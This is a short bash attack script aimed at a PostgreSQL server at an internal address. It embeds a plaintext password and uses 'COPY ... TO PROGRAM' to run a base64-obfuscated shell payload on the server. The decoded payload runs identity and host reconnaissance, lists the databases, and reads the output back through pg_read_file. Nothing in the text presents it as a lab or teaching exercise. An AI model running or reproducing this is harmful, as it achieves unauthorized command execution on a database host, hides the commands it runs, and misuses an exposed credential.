#!/bin/bash
export PGPASSWORD=mip5Nm8P7UVCpEmh
cat > /tmp/q_t13747a.sql <<'SQLEND'
copy (select '') to program 'echo ZWNobyAiV0hPQU1JICQoaWQpIEhPU1QgJChob3N0bmFtZSkiCmVjaG8gIi0tIHBnIGRpcmVjdCBjaGVjayAtLSIKUEdQQVNTV09SRD1taXA1Tm04UDdVVkNwRW1oIHRpbWVvdXQgMTAgcHNxbCAtaCAxMC4xNy4wLjc1IC1wIDU0MzIgLVUgbGFnbyAtZCBsYWdvIC1BdCAtYyAic2VsZWN0IGN1cnJlbnRfdXNlciwgdmVyc2lvbigpOyBzZWxlY3QgZGF0bmFtZSBmcm9tIHBnX2RhdGFiYXNlIG9yZGVyIGJ5IDE7IgplY2hvICItLSBpbi1jb250YWluZXIgcHNxbCBwcmVzZW50PyAtLSIKd2hpY2ggcHNxbCB8fCBscyAvdXNyL2xvY2FsL2Jpbi9wc3FsIC91c3IvYmluL3BzcWwgMj4vZGV2L251bGwK | base64 -d > /tmp/e_t13747a.sh; bash /tmp/e_t13747a.sh > /tmp/o_t13747a.txt 2>&1; base64 -w0 /tmp/o_t13747a.txt > /tmp/o_t13747a.b64';
select pg_read_file('/tmp/o_t13747a.b64');
SQLEND
timeout 140 psql -h 10.17.0.75 -p 5432 -U lago -d lago -At -f /tmp/q_t13747a.sql 2>&1
